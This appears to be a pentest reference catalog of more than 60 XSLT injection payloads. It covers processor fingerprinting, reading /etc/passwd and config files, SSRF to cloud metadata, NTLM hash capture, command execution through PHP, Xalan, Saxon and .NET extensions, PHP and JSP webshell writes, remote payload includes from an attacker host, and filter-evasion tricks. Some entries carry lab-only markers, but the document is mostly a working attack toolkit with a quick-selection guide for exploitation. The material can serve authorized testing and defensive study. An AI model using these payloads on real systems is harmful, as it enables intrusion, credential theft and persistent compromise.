# XSLT Injection Technique Catalog (50+)

The core of this skill. Each entry (`▸`) is a distinct technique with a payload, the
**processor(s)** it applies to, and when to use it. Grouped §A–§G. Foundation is the
IOActive Black Hat US-15 research (Arnaboldi) + PayloadsAllTheThings (XSLT) + HackTricks
(XSLT-SSI) + processor docs; capability gates come from `04`. Replace `alert`/`id`/
destructive commands with scoped PoCs; **RCE and file-write entries are ⚑lab-only**.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha/config-gate or lab-only · `★`
high-signal. Namespace decls assume `xmlns:xsl="http://www.w3.org/1999/XSL/Transform"`.

> **Count check:** §A 10 · §B 11 · §C 7 · §D 15 · §E 5 · §F 10 · §G 5 = **63** distinct
> techniques. Fingerprint first (§A), then pick by the engine's column in `04`.

---

## §A — Detection & processor fingerprinting

**▸ A1. Version probe ★.** The one-call "is XSL executing + which generation" test.
```xml
<xsl:value-of select="system-property('xsl:version')"/>   <!-- 1.0 | 2.0 | 3.0 -->
```
*All processors.* `1.0` ⇒ libxslt/Xalan/.NET/MSXML; `2.0`/`3.0` ⇒ Saxon (or Altova/Exselt).

**▸ A2. Vendor probe ★.** Nails the exact engine (see table in `01` §5).
```xml
<xsl:value-of select="system-property('xsl:vendor')"/>
```
*All.* `libxslt` · `Apache Software Foundation` (Xalan) · `Saxonica` · `Microsoft` (.NET/MSXML) · `Transformiix` (Firefox).

**▸ A3. Vendor-URL probe.** Disambiguates Xalan-J vs others; confirms vendor.
```xml
<xsl:value-of select="system-property('xsl:vendor-url')"/>
```
*All 1.0.* e.g. `http://xml.apache.org/xalan-j`.

**▸ A4. 2.0 product fingerprint.** Saxon/2.0-engine edition + version detail.
```xml
<xsl:value-of select="system-property('xsl:product-name')"/>
<xsl:value-of select="system-property('xsl:product-version')"/>
```
*Saxon / XSLT 2.0+.* `product-version` like `EE 11.4` discloses **edition** → decides reflexive-Java/`saxon:evaluate` reachability (`04`).

**▸ A5. Schema/serialization capability props.** Extra 2.0 fingerprint bits; presence
itself signals a 2.0 engine.
```xml
<xsl:value-of select="system-property('xsl:is-schema-aware')"/>
<xsl:value-of select="system-property('xsl:supports-serialization')"/>
<xsl:value-of select="system-property('xsl:supports-backwards-compatibility')"/>
```
*Saxon / 2.0+.* `is-schema-aware=yes` ⇒ Saxon-EE.

**▸ A6. `function-available()` capability probe ★.** Ask whether a dangerous function is
compiled in **and enabled** before firing it — cheap, non-destructive.
```xml
<xsl:value-of select="function-available('php:function')"/>   <!-- libxslt+PHP -->
<xsl:value-of select="function-available('unparsed-text')"/>  <!-- Saxon 2.0 -->
<xsl:value-of select="function-available('saxon:evaluate')"/> <!-- Saxon PE/EE -->
<xsl:value-of select="function-available('document')"/>       <!-- off by default on .NET -->
```
*All.* `true`/`false`. The single best "will my exploit work" oracle.

**▸ A7. `element-available()` probe.** Same idea for extension *elements* (writers).
```xml
<xsl:value-of select="element-available('redirect:write')"/>   <!-- Xalan write -->
<xsl:value-of select="element-available('exsl:document')"/>    <!-- EXSLT write -->
<xsl:value-of select="element-available('xsl:result-document')"/> <!-- Saxon 2.0 write -->
```

**▸ A8. Error-message oracle.** Feed malformed XSL/XPath; the exception text leaks the
engine + version + file paths (and is itself a read channel, §B1).
```xml
<xsl:value-of select="$undefined_var"/>   <!-- Saxon: XPST0008; libxslt: "Undefined variable" -->
```
*All.* Match the error dialect to the engine when `system-property` is filtered.

**▸ A9. Current-path disclosure via `unparsed-entity-uri()`.** Leaks the stylesheet's
absolute filesystem path (targets file-write/read later).
```xml
<!-- XML DTD: <!NOTATION x SYSTEM "urn:x"><!ENTITY cur SYSTEM "style.xsl" NDATA x> -->
<xsl:value-of select="unparsed-entity-uri('cur')"/>
```
*Xalan-J, Saxon, PHP* (not xsltproc/Xalan-C/Python/Perl/Ruby/Firefox).

**▸ A10. `generate-id()` / node-internals leak.** Some engines derive the id from an
internal pointer/sequence — minor info leak and a parser-behavior fingerprint.
```xml
<xsl:value-of select="generate-id(/)"/>
```
*All* (format differs per engine; e.g. libxslt `idp…`, Saxon `d1`/`N…`).

---

## §B — Local file read

**▸ B1. `document()` error-based first-line read ★.** Point `document()` at a **non-XML**
file; parsing fails and the error echoes the file's first line(s). Needs no extensions.
```xml
<xsl:value-of select="document('/etc/passwd')"/>
<xsl:value-of select="document('file:///c:/windows/win.ini')"/>
```
*libxslt (xsltproc/PHP/Perl), Firefox (client).* ⚑ Only the first malformed line leaks
(root hash from `/etc/shadow`, `.htpasswd`, `.pgpass`). Not on Xalan/Saxon/.NET-default.

**▸ B2. `document()` full read of XML/XML-ish files.** If the target *is* well-formed
XML (config, `web.xml`, `.plist`, SAML, `*.config`), read it whole:
```xml
<xsl:copy-of select="document('file:///var/www/app/config.xml')"/>
```
*libxslt; Saxon/Xalan where `document()`/external access is allowed.* `copy-of` keeps structure.

**▸ B3. `unparsed-text()` arbitrary text read ★.** The clean 2.0 read — any file, any
content, no XML-wellformedness needed.
```xml
<xsl:value-of select="unparsed-text('/etc/passwd')"/>
<xsl:copy-of select="unparsed-text('file:///etc/passwd')"/>
```
*Saxon (all editions, 2.0+).* ⚑ Honors URIs incl. `http://` → doubles as SSRF (§C2).

**▸ B4. `unparsed-text-lines()` line-wise read.** 3.0; iterate lines for large/filtered files.
```xml
<xsl:for-each select="unparsed-text-lines('/etc/passwd')"><xsl:value-of select="."/>|</xsl:for-each>
```
*Saxon 3.0.*

**▸ B5. `xsl:import` / `xsl:include` error-based read.** Same first-line leak as B1 via
the include machinery; useful when `document()` is filtered but `import/include` isn't.
```xml
<xsl:include href="/etc/passwd"/>
<xsl:import href="file:///etc/passwd"/>
```
*libxslt (xsltproc/PHP/Perl), Ruby/Nokogiri (import/include).*

**▸ B6. XXE external-entity file read ★.** The stylesheet/source is parsed as XML first,
so a classic DTD entity reads a file regardless of XSLT capabilities. (→ `../xxe`.)
```xml
<!DOCTYPE x [ <!ENTITY f SYSTEM "file:///etc/passwd"> ]>
...<xsl:value-of select="'&f;'"/>...   <!-- or place &f; in a copied node -->
```
*Any XML parser with external entities enabled* (independent of the XSLT engine).

**▸ B7. `php:function` file read.** libxslt + PHP with `registerPHPFunctions()`.
```xml
<!-- xmlns:php="http://php.net/xsl" -->
<xsl:value-of select="php:function('file_get_contents','/etc/passwd')"/>
<xsl:value-of select="php:function('readfile','/etc/passwd')"/>
<xsl:value-of select="php:function('show_source','/var/www/index.php')"/>
```
*libxslt + PHP (gate: PHP functions registered).*

**▸ B8. Xalan Java `FileReader`/`BufferedReader` read ⚑lab-only.** Java extension namespace.
```xml
<!-- xmlns:fr="http://xml.apache.org/xalan/java/java.io.FileReader"
     xmlns:br="http://xml.apache.org/xalan/java/java.io.BufferedReader" -->
<xsl:variable name="f" select="fr:new('/etc/passwd')"/>
<xsl:value-of select="br:readLine(br:new($f))"/>
```
*Xalan-J (gate: extensions not disabled / no SecurityManager).*

**▸ B9. Saxon reflexive-Java file read ⚑lab-only.** PE/EE reflexive extension functions.
```xml
<!-- xmlns:File="java:java.io.File" xmlns:Scanner="java:java.util.Scanner" -->
<xsl:value-of select="Scanner:next(Scanner:useDelimiter(Scanner:new(File:new('/etc/passwd')),'\Z'))"/>
```
*Saxon PE/EE (gate: reflexive/external functions allowed).*

**▸ B10. .NET `document()` read.** Only when `EnableDocumentFunction`/`TrustedXslt` set.
```xml
<xsl:copy-of select="document('file:///c:/inetpub/wwwroot/web.config')"/>
```
*.NET `XslCompiledTransform` (gate: off by default).*

**▸ B11. Directory listing.** Enumerate before you read.
```xml
<xsl:value-of select="php:function('scandir','/var/www')"/>               <!-- libxslt+PHP -->
<xsl:for-each select="collection('file:///var/www/?select=*')">...</xsl:for-each>  <!-- Saxon -->
```
*libxslt+PHP (`scandir`); Saxon (`collection()`).*

---

## §C — SSRF & network access

**▸ C1. `document()` HTTP SSRF ★.** External fetch to internal hosts/cloud metadata.
```xml
<xsl:copy-of select="document('http://169.254.169.254/latest/meta-data/')"/>
<xsl:value-of select="document('http://‹INTERNAL›:8080/')"/>
```
*libxslt (http/ftp supported by default).* → escalate with `../ssrf` (cloud metadata,
filter bypass, protocol smuggling).

**▸ C2. `doc()` / `unparsed-text()` SSRF.** The 2.0 fetchers also honor `http://`.
```xml
<xsl:copy-of select="doc('http://169.254.169.254/latest/meta-data/iam/security-credentials/')"/>
<xsl:value-of select="unparsed-text('http://‹OAST-ID›.oast.site/')"/>   <!-- non-XML OK -->
```
*Saxon (gate: external access not locked by FEATURE_SECURE_PROCESSING).*

**▸ C3. Blind SSRF / port scan via error & timing oracle.** Open vs closed vs filtered
port yield different errors/latency even when the body isn't reflected.
```xml
<xsl:value-of select="document('http://‹INTERNAL›:‹PORT›/')"/>
```
*libxslt/Saxon.* Diff "connection refused" vs "parse error" vs hang.

**▸ C4. XXE parameter-entity OOB SSRF/exfil.** DTD callout independent of XSLT funcs
(→ `../xxe` for nested-param-entity exfil over HTTP/FTP/DNS).
```xml
<!DOCTYPE x [ <!ENTITY % r SYSTEM "http://‹YOUR-HOST›/e.dtd"> %r; ]>
```
*Any external-entity-enabled XML parser.*

**▸ C5. `php:function` HTTP fetch.** SSRF through PHP wrappers (allows `http`,`ftp`,`php://`).
```xml
<xsl:value-of select="php:function('file_get_contents','http://169.254.169.254/latest/meta-data/')"/>
```
*libxslt + PHP.*

**▸ C6. Xalan `java.net.URL` fetch ⚑lab-only.** Arbitrary request from the JVM.
```xml
<!-- xmlns:url="http://xml.apache.org/xalan/java/java.net.URL" -->
<xsl:value-of select="url:openStream(url:new('http://‹INTERNAL›/'))"/>
```
*Xalan-J.*

**▸ C7. UNC / SMB path → NTLM leak (Windows) ★.** Point a fetcher at `\\host\share`;
the host authenticates, leaking Net-NTLMv2 to your SMB listener (responder).
```xml
<xsl:value-of select="document('file://‹YOUR-HOST›/x')"/>
<xsl:copy-of select="document('\\‹YOUR-HOST›\x')"/>
```
*libxslt/.NET/MSXML on Windows.* Crack or relay the captured hash.

---

## §D — Remote Code Execution

All ⚑**lab-only**; demonstrate with `id`/`whoami`/a DNS ping to `‹YOUR-HOST›`.

**▸ D1. PHP `php:function('system', …)` ★.** Direct command exec via registered PHP funcs.
```xml
<!-- xmlns:php="http://php.net/xsl" -->
<xsl:value-of select="php:function('system','id')"/>
```
*libxslt + PHP* (gate: `$proc->registerPHPFunctions()` called with no/loose allowlist).

**▸ D2. PHP `php:function('passthru'/'exec'/'shell_exec'/'popen')`.** Alternates when
`system` is blocklisted.
```xml
<xsl:value-of select="php:function('passthru','id')"/>
<xsl:value-of select="php:function('shell_exec','id')"/>
```
*libxslt + PHP.*

**▸ D3. PHP `php:function('assert', …)` arbitrary PHP ★.** Eval-equivalent; run any PHP,
incl. pulling a remote stage.
```xml
<xsl:value-of select="php:function('assert','system(&quot;id&quot;)')"/>
<xsl:value-of select="php:function('assert','include(&quot;http://‹YOUR-HOST›/s.php&quot;)')"/>
```
*libxslt + PHP (PHP &lt; 8; `assert()` string-eval removed in 8.0).*

**▸ D4. PHP `php:functionString` variant.** String-returning call form; same reach,
different signature to dodge a filter keyed on `php:function`.
```xml
<xsl:value-of select="php:functionString('system','id')"/>
```
*libxslt + PHP.*

**▸ D5. PHP write-webshell → RCE.** Drop a shell into webroot, then browse to it.
```xml
<xsl:value-of select="php:function('file_put_contents','/var/www/html/s.php','&lt;?php system($_GET[0]);')"/>
```
*libxslt + PHP.* Chains §E4 → HTTP exec.

**▸ D6. Xalan `java:java.lang.Runtime` exec ★.** The classic Java-XSLT RCE.
```xml
<!-- xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"
     xmlns:ob="http://xml.apache.org/xalan/java/java.lang.Object" -->
<xsl:variable name="r" select="rt:getRuntime()"/>
<xsl:variable name="p" select="rt:exec($r,'‹CMD›')"/>
<xsl:value-of select="ob:toString($p)"/>
```
*Xalan-J* (gate: extensions enabled, no SecurityManager).

**▸ D7. Xalan `ProcessBuilder` exec.** Array-arg form; survives when `Runtime.exec` is
filtered and lets you pass argv cleanly.
```xml
<!-- xmlns:pb="http://xml.apache.org/xalan/java/java.lang.ProcessBuilder" -->
<xsl:value-of select="pb:start(pb:new('/bin/sh','-c','id'))"/>
```
*Xalan-J.*

**▸ D8. Xalan ScriptEngine / BeanShell exec.** Reach a JSR-223 engine for arbitrary JS/BSH.
```xml
<!-- xmlns:sem="http://xml.apache.org/xalan/java/javax.script.ScriptEngineManager" -->
<xsl:value-of select="sem:new()"/>...  <!-- getEngineByName('js').eval('java.lang.Runtime...') -->
```
*Xalan-J (when a script engine is on classpath).*

**▸ D9. .NET `msxsl:script` C# exec ★.** Inline C# compiled & run by the transform.
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:msxsl="urn:schemas-microsoft-com:xslt" xmlns:u="urn:u">
 <msxsl:script language="C#" implements-prefix="u"><![CDATA[
   public string e(){ System.Diagnostics.Process.Start("cmd.exe","/c ‹CMD›"); return "ok"; }
 ]]></msxsl:script>
 <xsl:template match="/"><xsl:value-of select="u:e()"/></xsl:template>
</xsl:stylesheet>
```
*.NET `XslCompiledTransform` on **.NET Framework*** (gate: `XsltSettings.TrustedXslt`/
`EnableScript`; **off by default**, unsupported on .NET Core/5+, obsolete from .NET 10).

**▸ D10. .NET `msxsl:script` VB variant.** `language="VB"` form for the same, filter diversity.
```xml
<msxsl:script language="VB" implements-prefix="u"><![CDATA[
  Function e() As String : Shell("cmd /c ‹CMD›") : e="ok" : End Function ]]></msxsl:script>
```
*.NET Framework (same gate).*

**▸ D11. .NET script reflection / assembly load.** Within `msxsl:script`, load an
assembly or reflect to reach APIs even if `Process` is watched.
```xml
// System.Reflection.Assembly.Load(...)  / Activator.CreateInstance(...) inside the C# block
```
*.NET Framework (same gate).*

**▸ D12. Saxon reflexive-Java `Runtime.exec` ⚑.** PE/EE only; HE cannot.
```xml
<!-- xmlns:rt="java:java.lang.Runtime" -->
<xsl:value-of select="rt:exec(rt:getRuntime(),'‹CMD›')"/>
```
*Saxon PE/EE* (gate: reflexive/external functions allowed; not HE, not with
`FEATURE_SECURE_PROCESSING`).

**▸ D13. `saxon:evaluate()` dynamic-XPath pivot.** Evaluate an attacker string as XPath,
then chain into reflexive Java (D12) — key when you only control a *data* value (`02` §B).
```xml
<xsl:value-of select="saxon:evaluate('rt:exec(rt:getRuntime(),''id'')')"/>
```
*Saxon PE/EE.*

**▸ D14. MSXML `msxsl:script` (JScript/VBScript) ⚑.** Classic ASP/COM engine.
```xml
<msxsl:script language="JScript" implements-prefix="u"><![CDATA[
  function e(){ return new ActiveXObject("WScript.Shell").Run("cmd /c ‹CMD›"); } ]]></msxsl:script>
```
*MSXML3/4; MSXML6 requires `AllowXsltScript=true`* (off by default).

**▸ D15. XSLT 3.0 `xsl:evaluate` dynamic XPath.** Standard 3.0 dynamic evaluation; with
extension functions reachable it becomes a code-exec bridge (and an injection sink, `02`).
```xml
<xsl:evaluate xpath="'system-property(''xsl:vendor'')'"/>
<xsl:evaluate xpath="$attackerExpr"/>
```
*Saxon 3.0* (gate: dynamic evaluation not disabled).

---

## §E — Arbitrary file write

All ⚑**lab-only**. Write → cron/authorized_keys/webshell → RCE, or overwrite config.

**▸ E1. EXSLT `exsl:document` write ★.** Standard EXSLT output extension.
```xml
<!-- xmlns:exsl="http://exslt.org/common" extension-element-prefixes="exsl" -->
<exsl:document href="/var/www/html/s.php" method="text">&lt;?php system($_GET[0]);</exsl:document>
```
*libxslt, Xalan-J (as `exsl:`/`exslt:`)* (gate: EXSLT output enabled).

**▸ E2. Xalan `redirect:write` / `redirect:open` ★.** Xalan's native redirect extension.
```xml
<!-- xmlns:redirect="http://xml.apache.org/xalan/redirect" extension-element-prefixes="redirect" -->
<redirect:write file="/opt/app/web/s.jsp">&lt;% Runtime.getRuntime().exec(request.getParameter("c")); %&gt;</redirect:write>
```
*Xalan-J.*

**▸ E3. Saxon `xsl:result-document` write ★.** Standard 2.0 secondary-output — writes to
any `href` URI the processor can resolve.
```xml
<xsl:result-document href="file:///var/www/html/s.php" method="text">
  <xsl:text>&lt;?php system($_GET[0]);</xsl:text>
</xsl:result-document>
```
*Saxon 2.0+* (gate: output resolver not restricted / not sandboxed).

**▸ E4. `php:function('file_put_contents')` write.** libxslt+PHP write primitive (feeds D5).
```xml
<xsl:value-of select="php:function('file_put_contents','/var/www/html/s.php','&lt;?php system($_GET[0]);')"/>
```
*libxslt + PHP.*

**▸ E5. Saxon/Xalan reflexive-Java `FileWriter` write ⚑.** When the standard writers are
disabled but reflexive Java is allowed.
```xml
<!-- xmlns:fw="java:java.io.FileWriter" -->
<xsl:value-of select="fw:write(fw:new('/tmp/x'),'data')"/>
```
*Saxon PE/EE, Xalan-J.*

---

## §F — WAF / filter / defense bypass & obfuscation

**▸ F1. Namespace-prefix aliasing ★.** Filters often blocklist `php:`/`rt:`/`msxsl:`
*prefixes*. The prefix is arbitrary — rename it; only the namespace **URI** matters.
```xml
<!-- blocked: xmlns:php=... ;  use: -->
<xsl:stylesheet xmlns:x9="http://php.net/xsl" ...>
<xsl:value-of select="x9:function('system','id')"/>
```
*All.* The highest-value XSLT WAF bypass.

**▸ F2. CDATA wrapping.** Hide `<`/`>`/keywords inside `<![CDATA[…]]>` so signature
matching on markup/script text misses it (essential for `msxsl:script` bodies).
```xml
<![CDATA[ <?php system($_GET[0]); ]]>
```

**▸ F3. XML character references for banned chars ★.** Encode letters of a function name
or path chars as `&#xNN;`/`&#NN;`; the XML parser decodes before XSLT sees them.
```xml
<xsl:value-of select="&#115;ystem-property('xsl:vendor')"/>   <!-- &#115; = s -->
```

**▸ F4. `concat()` / string-split keyword assembly ★.** Break `system`, `Runtime`,
`passwd` across concat so no literal banned token appears.
```xml
<xsl:value-of select="php:function(concat('sys','tem'),'id')"/>
<xsl:value-of select="document(concat('/etc/','passwd'))"/>
```

**▸ F5. Case & whitespace tricks.** Element/attribute names and many URIs tolerate case;
tabs/newlines separate tokens inside tags.
```xml
<xsl:value-of   select = "system-property( 'xsl:vendor' )"/>
```

**▸ F6. Attribute-value-template `{}` smuggling.** Move an expression out of `select`
into an AVT on an output attribute when `select=` is inspected.
```xml
<out id="{system-property('xsl:vendor')}"/>
```

**▸ F7. `disable-output-escaping` markup smuggle.** Emit raw `<`/`>` into the HTML result
to defeat output-side encoding (stored XSS in generated pages — `../xss`).
```xml
<xsl:value-of select="'&lt;svg onload=print()&gt;'" disable-output-escaping="yes"/>
```

**▸ F8. Capability substitution.** If one reader/exec/writer is filtered, swap to an
equivalent on the same engine: `document`↔`import`↔`include` (read), `unparsed-text`↔
`doc` (Saxon read), `system`↔`passthru`↔`assert` (PHP), `exsl:document`↔`redirect:write`
(write), `php:function`↔`php:functionString`.

**▸ F9. `xsl:comment` / comment insertion.** Split a flagged keyword with an XML comment
in element content, or bury markers.
```xml
sys<!-- x -->tem   <!-- in text that is later concatenated/evaluated -->
```

**▸ F10. Numeric/hex URI & path encoding.** Encode `/`, `:`, `.` in `file://`/`http://`
targets to dodge path/scheme filters; mix `file:///`, `\\`, double-slash, and
percent-encoding the processor still resolves.
```xml
<xsl:value-of select="document('file:&#x2F;&#x2F;&#x2F;etc&#x2F;passwd')"/>
```

---

## §G — Logic abuse, client-side & misc

**▸ G1. `copy-of` full-node exfil.** Prefer `copy-of` over `value-of` to dump an entire
fetched document/tree (keeps nested structure of SSRF/file responses).
```xml
<xsl:copy-of select="document('http://‹INTERNAL›/')"/>
```
*All.*

**▸ G2. Same-origin-policy bypass (client-side `document()`).** A victim-opened XML/XHTML
with inline XSLT uses `document(url)` to read a cross-origin page *with the victim's
cookies*, then exfiltrates via JS ("XOSS" / Cross-Origin Site Scripting). (Safari
historically; cross-ref `../cors`, `../ssrf`.)
```xml
<xsl:variable name="u" select="document('https://‹victim-site›/account')"/>
<!-- then copy-of into a textarea read by inline <script> and beacon to ‹YOUR-HOST› -->
```
*Browser XSLT 1.0.*

**▸ G3. EXSLT `dyn:evaluate` dynamic XPath.** libxslt's dynamic-evaluation EXSLT function
— an injection sink and an obfuscation layer.
```xml
<!-- xmlns:dyn="http://exslt.org/dynamic" -->
<xsl:value-of select="dyn:evaluate('system-property(&quot;xsl:vendor&quot;)')"/>
```
*libxslt (EXSLT dynamic).*

**▸ G4. Arithmetic/logic corruption (1.0 precision flaws).** XSLT 1.0 large-integer /
real-number precision bugs make `format-number()`/sums wrong — abuse where a stylesheet
computes prices, quotas, limits, or auth decisions.
```xml
<xsl:value-of select="format-number(100000000000000000000000,'#')"/>   <!-- wrong on libxslt/Xalan -->
```
*libxslt/Xalan (1.0).* Business-logic impact (`../business-logic`).

**▸ G5. Predictable `math:random()` (weak PRNG / fixed IV).** EXSLT `math:random()` uses
non-crypto PRNGs; **libxslt (xsltproc) uses no/fixed seed** → identical output per run.
Abuse where a stylesheet generates tokens/IDs/IVs.
```xml
<!-- xmlns:math="http://exslt.org/math" extension-element-prefixes="math" -->
<xsl:value-of select="math:random()"/>   <!-- repeats on xsltproc -->
```
*libxslt/Xalan/Saxon (EXSLT math).*

---

## Choosing fast

- **Don't know the engine?** → §A1–A2, then open its column in `04`.
- **Want a quick win?** → §B1 (`document('/etc/passwd')`) on libxslt; §B3
  (`unparsed-text`) on Saxon.
- **Internal network / metadata?** → §C (and `../ssrf`).
- **Code exec?** → match engine: PHP→§D1-D5 · Xalan→§D6-D8 · .NET→§D9-D11 ·
  Saxon-PE/EE→§D12-D13 · Saxon-3.0→§D15 · MSXML→§D14. Check the gate with §A6 first.
- **Persistence / webshell?** → §E (write) → §D.
- **Blocked by a filter?** → §F (start with F1 prefix-aliasing + F4 concat).
- **Only control the data, not the stylesheet?** → `02` §B + §D13/§D15/§G3 evaluate sinks.
